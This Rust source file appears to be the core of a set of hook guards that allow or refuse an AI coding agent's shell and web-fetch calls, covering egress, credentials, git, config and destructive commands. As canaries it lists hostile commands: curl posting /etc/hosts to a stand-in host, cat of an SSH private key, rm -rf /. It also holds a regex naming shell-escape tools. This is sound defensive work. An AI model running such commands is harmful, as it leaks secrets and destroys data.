//! One Bash guard at a time, judged as guards/judge.py judges it with that one guard: the call is read, the guard judges the command,
//! the command is read in pieces where it is easily misread (lib/extras.py), and its plain spelling is judged too
//! (lib/unmask.py). Exit code 0 allows, 2 refuses; nothing else is an answer.

pub mod command;
pub mod config;
pub mod credential;
pub mod disk;
pub mod egress;
pub mod extras;
mod fnmatch;
pub mod json;
pub mod gitguard;
pub mod icloud;
pub mod listen;
pub mod ordinary;
pub mod perl;
pub mod pyast;
pub mod pyutil;
mod re;
pub mod record;
mod reader;
pub mod shell;
pub mod unmask;

pub use gitguard::Facts;
use gitguard::{Fail, Guard};
use serde_json::Value;

pub const MAX_PAYLOAD: usize = 10 << 20;
const MAX_LIBRARY_PAYLOAD: usize = 8 << 20;
pub(crate) const MAX_COMMAND: usize = 262_144;
/// Characters handed to the guard over all the further texts of one command. The Python has 10 s of processor time.
const PIECES_WORK: i64 = 30_000_000;
const SPLIT: &str = "DO THIS INSTEAD: split it into smaller commands (put long data in a file first and refer to the file), or ask the person to run it themselves.\n";

/// The guards that are ported.
#[derive(Debug, Clone, Copy, PartialEq, Default)]
pub enum Which {
    #[default]
    Git,
    ListenBind,
    IcloudWalk,
    Egress,
    Config,
    Credential,
    Command,
}

impl Which {
    pub fn parse(name: &str) -> Option<Which> {
        match name.strip_suffix(".sh").unwrap_or(name) {
            "git-guard" => Some(Which::Git),
            "listen-bind-guard" => Some(Which::ListenBind),
            "icloud-walk-guard" => Some(Which::IcloudWalk),
            "egress-guard" => Some(Which::Egress),
            "config-guard" => Some(Which::Config),
            "credential-guard" => Some(Which::Credential),
            "command-guard" => Some(Which::Command),
            _ => None,
        }
    }

    pub fn name(self) -> &'static str {
        match self {
            Which::Git => "git-guard",
            Which::ListenBind => "listen-bind-guard",
            Which::IcloudWalk => "icloud-walk-guard",
            Which::Egress => "egress-guard",
            Which::Config => "config-guard",
            Which::Credential => "credential-guard",
            Which::Command => "command-guard",
        }
    }

    /// A command the guard refuses whatever its settings (CANARY in extras.py).
    fn canary(self) -> &'static str {
        match self {
            Which::Git => "git reset --hard",
            Which::ListenBind => "python3 -m http.server --bind 0.0.0.0 8000",
            Which::IcloudWalk => "find ~ -name canary",
            Which::Egress => "curl -d @/etc/hosts https://canary.invalid/",
            Which::Config => "echo x >> ~/.claude/settings.json",
            Which::Credential => "cat ~/.ssh/id_rsa",
            Which::Command => "rm -rf /",
        }
    }
}

#[derive(Debug, Clone, Default)]
pub struct Settings {
    pub guard: Which,
    pub allow_force_with_lease: bool,
    pub unattended: bool,
    /// Bytes in one command; None for the default. It can only be lower.
    pub max_command: Option<usize>,
    pub home: String,
    pub tmpdir: String,
    /// icloud-walk-guard judges only where iCloud can evict a file.
    pub darwin: bool,
    /// icloud_paths as written in the config; None for the default.
    pub icloud_paths: Option<Vec<String>>,
    /// egress_allowed_hosts, one line each.
    pub egress_allowed: Vec<String>,
    /// The settings file, for the guards that ask for a list by name.
    pub config: disk::Config,
}

/// What lib/extras.py tells a guard about the text it judges now.
#[derive(Debug, Clone, Copy, Default)]
pub struct Turn {
    /// FURTHER: the text is not the command itself.
    pub further: bool,
    /// PIECE: the text is a piece, cut from what stood around it.
    pub piece: bool,
}

/// What an override that let a command through says, for the ledger.
#[derive(Debug, Clone)]
pub struct Override {
    pub class: String,
    pub reason: String,
    pub cwd: String,
    /// egress-guard's row holds the command, secrets blanked.
    pub subject: Option<String>,
    /// command-guard's row holds both what was refused (reason) and what the person said.
    pub declared: Option<String>,
}

#[derive(Debug, Clone)]
pub enum Verdict {
    Allow { overridden: Option<Override> },
    Block { rule: String, message: String },
}

impl Verdict {
    pub fn blocked(&self) -> bool {
        matches!(self, Verdict::Block { .. })
    }
}

const ALLOW: Verdict = Verdict::Allow { overridden: None };

pub(crate) fn block(rule: &str, message: String) -> Verdict {
    Verdict::Block { rule: rule.to_string(), message }
}

pub(crate) fn too_complex(guard: Which, why: &str) -> Verdict {
    let name = guard.name();
    block(
        "TOO_COMPLEX",
        format!("BLOCKED by {name} [TOO_COMPLEX]: {why}, so it cannot be checked within the hook's time limit and is refused rather than let through unchecked.\n{SPLIT}"),
    )
}

/// str(data.get("cwd") or "")
fn cwd_of(data: &Value) -> String {
    match data.get("cwd") {
        Some(Value::String(s)) => s.clone(),
        Some(Value::Number(n)) if n.as_f64() != Some(0.0) => n.to_string(),
        _ => String::new(),
    }
}

/// The folder judge.py hands the settings reader: the call's, or / when it names none.
pub(crate) fn call_folder(data: &Value) -> String {
    match data.get("cwd").and_then(Value::as_str).map(|c| c.trim_end_matches('\n')) {
        Some(c) if !c.is_empty() => c.to_string(),
        _ => "/".into(),
    }
}

pub(crate) fn truthy(v: &Value) -> bool {
    match v {
        Value::Null => false,
        Value::Bool(b) => *b,
        Value::Number(n) => n.as_f64() != Some(0.0),
        Value::String(s) => !s.is_empty(),
        Value::Array(a) => !a.is_empty(),
        Value::Object(o) => !o.is_empty(),
    }
}

pub(crate) fn shell_tool(data: &Value) -> bool {
    matches!(data.get("tool_name").and_then(Value::as_str), Some("Bash") | Some("Monitor"))
}

/// The guard itself on one command: run(name, find) in its .sh file.
fn guard(data: &Value, command: Option<&str>, settings: &Settings, facts: &dyn Facts, turn: Turn) -> Verdict {
    if let Some(c) = command {
        let most = settings.max_command.unwrap_or(MAX_COMMAND).min(MAX_COMMAND);
        if shell_tool(data) && c.len() > most {
            return too_complex(settings.guard, &format!("this command is {} bytes long, over the {most} this guard reads", c.len()));
        }
    }
    match settings.guard {
        Which::Egress => return egress_guard(data, command, settings, facts),
        Which::Config => return config::judge(data, command, settings, turn),
        Which::Credential => return credential::judge(data, command, settings, turn),
        Which::Command => return command::judge(data, command, settings, turn),
        Which::Git | Which::ListenBind | Which::IcloudWalk => {}
    }
    if !shell_tool(data) {
        return ALLOW;
    }
    let Some(cmd) = command else { return ALLOW };
    if pyutil::strip(cmd).is_empty() {
        return ALLOW;
    }
    let cwd = cwd_of(data);
    let perl_env = perl::env_named(cmd);
    let found = match settings.guard {
        Which::Git => Guard::new(facts, settings.allow_force_with_lease, perl_env)
            .find(cmd, &cwd, 0)
            .map(|c| c.map(gitguard::message)),
        Which::ListenBind => listen::find(cmd, perl_env),
        Which::IcloudWalk => icloud::find(cmd, &cwd, perl_env, settings, facts),
        Which::Egress | Which::Config | Which::Credential | Which::Command => unreachable!("answered above"),
    };
    let hit = match found {
        Ok(None) | Err(Fail::Unsure) => return ALLOW, // unsure what the command does: allow it
        Ok(Some(h)) => h,
        Err(Fail::TooComplex(why)) => return too_complex(settings.guard, why),
    };
    let cls = hit.cls;
    let mut what = hit.what;
    let reason = match gitguard::override_reason(cmd) {
        Ok(r) => r,
        Err(_) => return too_complex(settings.guard, "it takes more work to read than the check allows"),
    };
    if !reason.is_empty() {
        if !settings.unattended {
            return Verdict::Allow { overridden: Some(Override { class: cls.to_string(), reason, cwd, subject: None, declared: None }) };
        }
        what.push_str(" CLAUDE_GUARD_OVERRIDE is refused in unattended mode, because nobody is there to mean it.");
    }
    block(cls, format!("BLOCKED by {} [{cls}]: {what}\nDO THIS INSTEAD: {}\n", settings.guard.name(), hit.instead))
}

/// The dispatch at the end of egress-guard.sh: a WebFetch URL, or a command's findings, all of them.
fn egress_guard(data: &Value, command: Option<&str>, settings: &Settings, facts: &dyn Facts) -> Verdict {
    let tool = data.get("tool_name").and_then(Value::as_str).unwrap_or("");
    let input = data.get("tool_input").filter(|t| t.is_object());
    let too_much = |why: &str| too_complex(Which::Egress, why);
    let judged = || -> Result<(Vec<(&'static str, String)>, Option<String>, String), Fail> {
        let text = |key: &str| input.and_then(|t| t.get(key)).filter(|v| truthy(v));
        let allowed = &settings.egress_allowed;
        if tool == "WebFetch" {
            let url = text("url").map_or(String::new(), |v| v.as_str().map_or_else(|| v.to_string(), String::from));
            let mut e = egress::Egress::new(facts, allowed, settings.unattended, false)?;
            let mut found = Vec::new();
            if settings.unattended {
                let (h, n) = e.url_parts(&url)?;
                if n > 128 && !h.is_empty() && !e.host_ok(&h)? {
                    found.push(("BULK_QUERY", format!("{n} chars of query -> {h}")));
                }
            }
            return Ok((found, None, url));
        }
        if tool != "Bash" && tool != "Monitor" {
            return Ok((Vec::new(), None, String::new()));
        }
        let Some(cmd) = command else {
            return Ok((Vec::new(), None, String::new()));
        };
        let perl_env = perl::env_named(cmd);
        let mut cmd = cmd;
        let mut over = None;
        if let Some(c) = re::caps(&egress::OVERRIDE, cmd, 0)? {
            let g = c.get(1).or_else(|| c.get(2)).or_else(|| c.get(3)).map_or("", |m| m.as_str());
            over = Some(pyutil::strip(g).to_string());
            cmd = &cmd[c.get(0).map_or(0, |m| m.end())..];
        }
        let mut e = egress::Egress::new(facts, allowed, settings.unattended, perl_env)?;
        e.judge(cmd, 0)?;
        Ok((e.findings(), over, cmd.to_string()))
    };
    let (findings, over, subject) = match judged() {
        Ok(x) => x,
        Err(Fail::Unsure) => return ALLOW, // a defect in the parser must never break ordinary work
        Err(Fail::TooComplex(why)) => return too_much(why),
    };
    if findings.is_empty() {
        return ALLOW;
    }
    let mut codes: Vec<&str> = findings.iter().map(|f| f.0).collect();
    codes.sort_unstable();
    codes.dedup();
    let joined = codes.join("/");
    if let Some(reason) = over.as_ref().filter(|o| !o.is_empty() && !settings.unattended) {
        let subject = egress::redact(&subject).unwrap_or_default();
        let reason = reason.chars().take(300).collect();
        return Verdict::Allow { overridden: Some(Override { class: joined, reason, cwd: String::new(), subject: Some(subject), declared: None }) };
    }
    const HOST_CLASSES: [&str; 6] = ["REQUEST_BODY", "FILE_IN_ARGS", "RAW_SOCKET", "REMOTE_COPY", "SCRIPT_SEND", "BULK_QUERY"];
    let hint = |c: &str| match c {
        "REQUEST_BODY" => "to read a page, drop the body and fetch the URL with a plain GET",
        "FILE_IN_ARGS" => "do not splice file or environment contents into a request; fetch without them",
        "RAW_SOCKET" => "raw sockets to remote hosts are not needed to read anything; use a plain HTTP GET",
        "REMOTE_COPY" => "copy from the remote host to here if you need its files; do not push local files out",
        "SCRIPT_SEND" => "read with a GET in the script, or write the result to a local file and report its path",
        "DNS_TUNNEL" => "look up a real hostname; a name this long is the shape of data hidden in DNS",
        "BULK_QUERY" => "request the resource by its own URL and filter the response locally",
        _ => "write the text to a local file and report its path for a person to publish",
    };
    let to_host = codes.iter().all(|c| HOST_CLASSES.contains(c));
    let why: Vec<&str> = findings.iter().map(|f| f.1.as_str()).collect();
    let mut message = format!(
        "BLOCKED by egress-guard [{joined}]: this command would send local data off this machine{}: {}.\n",
        if to_host { " to a host that is not on the egress allow list" } else { "" },
        why.join("; ")
    );
    if over.is_some_and(|o| !o.is_empty()) && settings.unattended {
        message.push_str("The CLAUDE_GUARD_OVERRIDE prefix was refused: this is an unattended run, so nobody is present to mean it.\n");
    }
    let mut tail = Vec::new();
    if codes.iter().any(|c| HOST_CLASSES.contains(c)) {
        tail.push("if this destination is genuinely the user's, they can add the host to egress_allowed_hosts in the safety config");
    }
    if !settings.unattended {
        tail.push("if the user agrees this one command is fine, rerun it as: CLAUDE_GUARD_OVERRIDE='<reason>' <the same command>");
    }
    let hints: Vec<&str> = codes.iter().map(|c| hint(c)).collect();
    message.push_str(&format!("DO THIS INSTEAD: {}.", hints.join("; ")));
    if !tail.is_empty() {
        message.push_str(&format!(" Otherwise, {}.", tail.join("; or ")));
    }
    message.push('\n');
    block(&joined, message)
}

fn command_of(data: &Value) -> Option<&str> {
    data.get("tool_input")?.get("command")?.as_str()
}

/// MARKS in judge.py: with one of these in the payload the command may be judged in pieces.
fn marks(p: &[u8]) -> bool {
    let at = |i: usize| p.get(i).copied().unwrap_or(0);
    (0..p.len()).any(|i| match p[i] {
        b'<' => at(i + 1) == b'<' || at(i + 1) == b'(',
        b'$' => matches!(at(i + 1), b'<' | b'>' | b'(' | b'{'),
        b'>' => at(i + 1) == b'(',
        b'`' | b'#' => true,
        b'\\' | b'\'' | b'"' => {
            if p[i] == b'\\' && at(i + 1) == b'u' {
                return true;
            }
            if b"<>;&|()".contains(&at(i + 1)) {
                return true;
            }
            let mut j = i + 1;
            while at(j).is_ascii_digit() {
                j += 1;
            }
            j > i + 1 && matches!(at(j), b'<' | b'>')
        }
        _ => false,
    })
}

/// The pieces of one command, judged: Judge.pieces in extras.py.
struct Pieces<'a> {
    data: &'a Value,
    settings: &'a Settings,
    facts: &'a dyn Facts,
    work: i64,
    w: extras::Work,
    canary: bool,
    turn: Turn,
}

/// A refusal that ends the whole call.
type End<T> = Result<T, Verdict>;

fn unread_by(guard: Which, why: &str) -> Verdict {
    let name = guard.name();
    block(
        "TOO_COMPLEX",
        format!("BLOCKED by {name} [TOO_COMPLEX]: this command could not be judged in pieces ({why}), so it is refused rather than let through unchecked.\n{SPLIT}"),
    )
}

fn gave(guard: Which) -> impl Fn(re::Give) -> Verdict {
    move |_| unread_by(guard, "more work than the check allows")
}

impl Pieces<'_> {
    /// The guard on another command in this call: whether it refuses. Its limits refuse the whole call.
    fn ask(&mut self, command: &str) -> End<Option<Verdict>> {
        self.work -= command.len() as i64 + 2_000;
        if self.work < 0 {
            return Err(unread_by(self.settings.guard, "it takes too long"));
        }
        match guard(self.data, Some(command), self.settings, self.facts, self.turn) {
            Verdict::Allow { .. } => Ok(None),
            Verdict::Block { rule, message } if rule == "TOO_COMPLEX" => Err(Verdict::Block { rule, message }),
            v => Ok(Some(v)),
        }
    }

    /// Whether the guard still refuses its canary after this text.
    fn sees(&mut self, command: &str) -> End<bool> {
        if !self.canary {
            return Ok(true);
        }
        let canary = self.settings.guard.canary();
        let rest = extras::after_override(command).map_err(gave(self.settings.guard))?;
        let text = match rest {
            Some(r) => format!(":\n{r}\n{canary}"),
            None => format!("{command}\n{canary}"),
        };
        Ok(self.ask(&text)?.is_some())
    }

    /// Judge one text and its plain spelling. Whether the guard followed both to the end.
    fn followed(&mut self, text: &str) -> End<bool> {
        let (plain, status) = unmask::plain_status(text);
        if status == unmask::Status::GaveUp {
            return Err(unread_by(self.settings.guard, "ValueError: its plain spelling could not be worked out"));
        }
        self.work -= text.len() as i64;
        let mut good = true;
        for one in [text, if plain != text { plain.as_str() } else { "" }] {
            if one.is_empty() {
                continue;
            }
            if let Some(refusal) = self.ask(one)? {
                return Err(refusal);
            }
            good = self.sees(one)? && good;
        }
        Ok(good)
    }

    /// The guard lost its place somewhere in these lines: judge them in halves, down to the line where it does.
    fn lines(&mut self, first: &str, names: &[String], lines: &[String], whole: bool, added: bool) -> End<()> {
        let with = |part: &[String]| {
            let all: Vec<&str> = names.iter().chain(part).map(String::as_str).collect();
            format!("{first}{}", all.join("\n"))
        };
        if lines.len() > 1 {
            let mid = lines.len() / 2;
            for half in [&lines[..mid], &lines[mid..]] {
                if !self.followed(&with(half))? {
                    self.lines(first, names, half, whole, added)?;
                }
            }
        } else if !whole {
            let Some(line) = lines.first() else { return Ok(()) };
            for (bit, _) in extras::bits(&mut self.w, line).map_err(gave(self.settings.guard))? {
                if !self.followed(&with(std::slice::from_ref(&bit)))? {
                    if added {
                        continue;
                    }
                    return Err(unread_by(self.settings.guard, "ValueError: a line of it could not be read"));
                }
            }
        }
        Ok(())
    }

    fn judge(&mut self, command: &str) -> End<()> {
        let found = extras::further(&mut self.w, command).map_err(gave(self.settings.guard))?;
        if found.is_empty() {
            return Ok(());
        }
        // a guard that allows its canary by itself is switched off, and is left alone
        self.canary = self.ask(self.settings.guard.canary())?.is_some();
        let lost = !self.sees(command)?;
        for one in found {
            self.turn.piece = !one.whole;
            let mut names = Vec::new();
            let mut seen = std::collections::HashSet::new();
            for x in &one.lines {
                if extras::is_named(x).map_err(gave(self.settings.guard))? && seen.insert(x.clone()) {
                    names.push(x.clone());
                }
            }
            for text in extras::texts(&mut self.w, &one.first, &one.lines).map_err(gave(self.settings.guard))? {
                if !self.followed(&text)? {
                    self.lines(&one.first, &names, &one.lines, one.whole, one.added)?;
                    break;
                }
            }
            if lost {
                // smaller groups, so that no two mistakes can cancel out unseen
                let n = one.lines.len();
                let step = if n <= 60 { 1 } else { 60.max(n / 8 + 1) };
                for group in one.lines.chunks(step) {
                    let mut all: Vec<&str> = names.iter().filter(|x| !group.contains(x)).map(String::as_str).collect();
                    all.extend(group.iter().map(String::as_str));
                    self.w.take(all.iter().map(|x| x.len()).sum()).map_err(gave(self.settings.guard))?;
                    if !self.followed(&format!("{}{}", one.first, all.join("\n")))? {
                        self.lines(&one.first, &names, group, one.whole, one.added)?;
                    }
                }
            }
        }
        Ok(())
    }
}

/// One run of the guard on a call, through the pieces when its launcher would.
fn run(payload: &[u8], data: &Value, command: Option<&str>, settings: &Settings, facts: &dyn Facts) -> Verdict {
    let whole = guard(data, command, settings, facts, Turn::default());
    if whole.blocked() || !marks(payload) {
        return whole;
    }
    if !shell_tool(data) {
        return whole;
    }
    // (data.get("tool_input") or {}).get("command") raises when tool_input is something else, and that refuses
    if data.get("tool_input").is_some_and(|t| truthy(t) && !t.is_object()) {
        return unread_by(settings.guard, "AttributeError");
    }
    let Some(command) = command else { return whole };
    let mut w = extras::Work::new();
    match extras::misread(&mut w, command) {
        Ok(false) => return whole,
        Ok(true) => {}
        Err(e) => return gave(settings.guard)(e),
    }
    let mut pieces = Pieces { data, settings, facts, work: PIECES_WORK, w, canary: false, turn: Turn { further: true, piece: false } };
    match pieces.judge(command) {
        Ok(()) => whole,
        Err(v) => v,
    }
}

/// SHAPES and PLAIN in judge.py: a command made only of plain words never starts the library.
fn may_hide(command: &str, payload_size: usize) -> Result<bool, re::Give> {
    re::re!(SHAPES, r"\$([^A-Za-z_]|(?=\n?\z))|\$IFS|(^|[ &])[A-Za-z_][A-Za-z0-9_]*[+]?=|(^|[^&<>|])&([^&>]|(?=\n?\z))|&&[\s\x1c-\x1f]*(?=\n?\z)|(^|[^A-Za-z0-9_.-])(sudo|doas|env|command|builtin|exec|nohup|nice|ionice|timeout|gtimeout|time|stdbuf|setsid|busybox|sh|bash|zsh|dash|ksh|eval|coproc|trap|awk|gawk|mawk|nawk|sed|xargs|[Pp][Ee][Rr][Ll][0-9.]*)((?=\n?\z)|[^A-Za-z0-9_.-])");
    let plain = command.bytes().all(|b| b.is_ascii_alphanumeric() || b" ^%+,./:=@_~$&-".contains(&b));
    Ok(payload_size > 4096 || !plain || re::has(&SHAPES, command)?)
}

/// One guard on one call: what it decided, and how it got there (for the log rows and the first line of a refusal).
#[derive(Debug, Clone)]
pub struct Look {
    pub verdict: Verdict,
    pub second_look: &'static str,
    /// The refusal came from the plain spelling, or from working it out.
    pub via_plain: bool,
    /// The plain spelling that was refused.
    pub judged: Option<String>,
    pub first_ms: u64,
}

pub fn judge(raw: &[u8], settings: &Settings, facts: &dyn Facts) -> Verdict {
    look(raw, settings, facts).verdict
}

/// The whole call. The only inputs are the payload, the settings and what `facts` reads from disk.
pub fn look(raw: &[u8], settings: &Settings, facts: &dyn Facts) -> Look {
    let begun = std::time::Instant::now();
    let only = |verdict: Verdict| Look {
        verdict,
        second_look: "skipped",
        via_plain: false,
        judged: None,
        first_ms: begun.elapsed().as_millis() as u64,
    };
    if raw.iter().all(|b| b" \t\n\r\x0b\x0c".contains(b)) {
        return only(block(
            "no-payload",
            "BLOCKED by judge [no-payload]: the guards received no tool call to judge, so this call is refused rather than waved through unchecked.\nDO THIS INSTEAD: ask the user to restart Claude Code.\n".into(),
        ));
    }
    if raw.len() > MAX_PAYLOAD {
        return only(call_too_long(settings.guard));
    }
    let unreadable = || {
        block(
            "UNREADABLE",
            "BLOCKED by GUARD [UNREADABLE]: this tool call could not be read, so it is refused rather than let through unchecked.\nDO THIS INSTEAD: send the call again in its usual form, or ask the person to run it themselves.\n".replace("GUARD", settings.guard.name()),
        )
    };
    let data: Value = match json::parse(&String::from_utf8_lossy(raw)) {
        Some(v @ Value::Object(_)) => v,
        _ => return only(unreadable()),
    };
    // no file can have such a name, and Python stops at it: what the guards make of it says nothing
    let nul = |v: Option<&Value>| v.and_then(Value::as_str).is_some_and(|s| s.contains('\0'));
    let input = data.get("tool_input");
    if nul(data.get("cwd")) || ["file_path", "notebook_path", "path"].iter().any(|k| nul(input.and_then(|t| t.get(k)))) {
        return only(unreadable());
    }
    // an empty credential_paths switches credential-guard off
    if settings.guard == Which::Credential && settings.config.list("credential_paths", &call_folder(&data)).is_empty() {
        return only(ALLOW);
    }
    let command = command_of(&data).map(String::from);
    let command = command.as_deref();
    let looks_twice = match command {
        Some(c)
            if shell_tool(&data)
                && !c.is_empty()
                && data.get("tool_response").is_none()
                && data.get("hook_event_name").and_then(Value::as_str) != Some("PostToolUse") =>
        {
            match may_hide(c, raw.len()) {
                Ok(x) => x,
                Err(e) => return only(gave(settings.guard)(e)),
            }
        }
        _ => false,
    };
    let end = raw.iter().rposition(|&b| b != b'\n').map_or(0, |k| k + 1);
    let first = run(&raw[..end], &data, command, settings, facts);
    let first = Look { second_look: if looks_twice { "not-needed" } else { "skipped" }, ..only(first) };
    let Some(command) = command else { return first };
    if first.verdict.blocked() || !looks_twice {
        return first;
    }
    let refused = |verdict: Verdict| Look { verdict, second_look: "refused", via_plain: true, ..first.clone() };
    let costly = || too_complex(settings.guard, "working out what it would run took more work than the check allows");
    if raw.len() > MAX_LIBRARY_PAYLOAD {
        return refused(costly());
    }
    let (plain, status) = unmask::plain_status(command);
    // every answer of the second reading is named here, so that a new one cannot be passed over
    match status {
        unmask::Status::GaveUp => return refused(costly()),
        // 0.7.0: a text that cannot be split is left to the first reading
        unmask::Status::Unsure | unmask::Status::Nothing | unmask::Status::Plain => {}
    }
    if pyutil::strip(&plain).is_empty() || plain == command {
        return Look { second_look: "nothing", ..first };
    }
    let mut plain_data = data.clone();
    plain_data["tool_input"]["command"] = Value::String(plain.clone());
    let call = python_dumps(&plain_data);
    let second = run(call.as_bytes(), &plain_data, Some(&plain), settings, facts);
    if second.blocked() {
        Look { verdict: second, second_look: "judged", via_plain: true, judged: Some(plain), ..first }
    } else {
        Look { second_look: "judged", ..first }
    }
}

pub fn call_too_long(guard: Which) -> Verdict {
    block(
        "CALL_TOO_LONG",
        "BLOCKED by GUARD [CALL_TOO_LONG]: this tool call was not read to its end, because it is over the 10 MB read here, so it is refused rather than let through unchecked.\nDO THIS INSTEAD: write the content in smaller parts, or ask the person to do it themselves.\n".replace("GUARD", guard.name()),
    )
}

/// json.dumps with its defaults: what the guard's launcher looks for marks in.
pub fn python_dumps(v: &Value) -> String {
    fn text(s: &str, out: &mut String) {
        out.push('"');
        for c in s.chars() {
            match c {
                '"' => out.push_str("\\\""),
                '\\' => out.push_str("\\\\"),
                '\n' => out.push_str("\\n"),
                '\r' => out.push_str("\\r"),
                '\t' => out.push_str("\\t"),
                '\x08' => out.push_str("\\b"),
                '\x0c' => out.push_str("\\f"),
                ' '..='\x7e' => out.push(c),
                _ => {
                    let mut b = [0u16; 2];
                    for u in c.encode_utf16(&mut b) {
                        out.push_str(&format!("\\u{u:04x}"));
                    }
                }
            }
        }
        out.push('"');
    }
    fn value(v: &Value, out: &mut String) {
        match v {
            Value::String(s) => text(s, out),
            Value::Array(a) => {
                out.push('[');
                for (i, x) in a.iter().enumerate() {
                    if i > 0 {
                        out.push_str(", ");
                    }
                    value(x, out);
                }
                out.push(']');
            }
            Value::Object(o) => {
                out.push('{');
                for (i, (k, x)) in o.iter().enumerate() {
                    if i > 0 {
                        out.push_str(", ");
                    }
                    text(k, out);
                    out.push_str(": ");
                    value(x, out);
                }
                out.push('}');
            }
            other => out.push_str(&other.to_string()),
        }
    }
    let mut out = String::new();
    value(v, &mut out);
    out
}

/// One call judged by several guards, in the order given: the strictest answer stands. None: allowed.
pub fn refusal(looks: &[(Which, Look)]) -> Option<String> {
    let mut shown: Vec<(String, Which, Vec<&'static str>)> = Vec::new();
    for (which, look) in looks {
        let Verdict::Block { message, .. } = &look.verdict else { continue };
        let opening = look.judged.as_ref().map_or(String::new(), |j| {
            format!("Judged as (disguise removed): {}\n", record::redact(j, 300))
        });
        // the same words from several guards are shown once, with the names of the others
        let same = opening + &message.replace(which.name(), "\0");
        match shown.iter_mut().find(|(text, _, _)| *text == same) {
            Some(x) => x.2.push(which.name()),
            None => shown.push((same, *which, Vec::new())),
        }
    }
    if shown.is_empty() {
        return None;
    }
    let mut out = String::new();
    for (text, which, others) in shown {
        if !others.is_empty() {
            out.push_str(&format!("The refusal below is also for: {}.\n", others.join(", ")));
        }
        out.push_str(&text.replace('\0', which.name()));
    }
    Some(out)
}
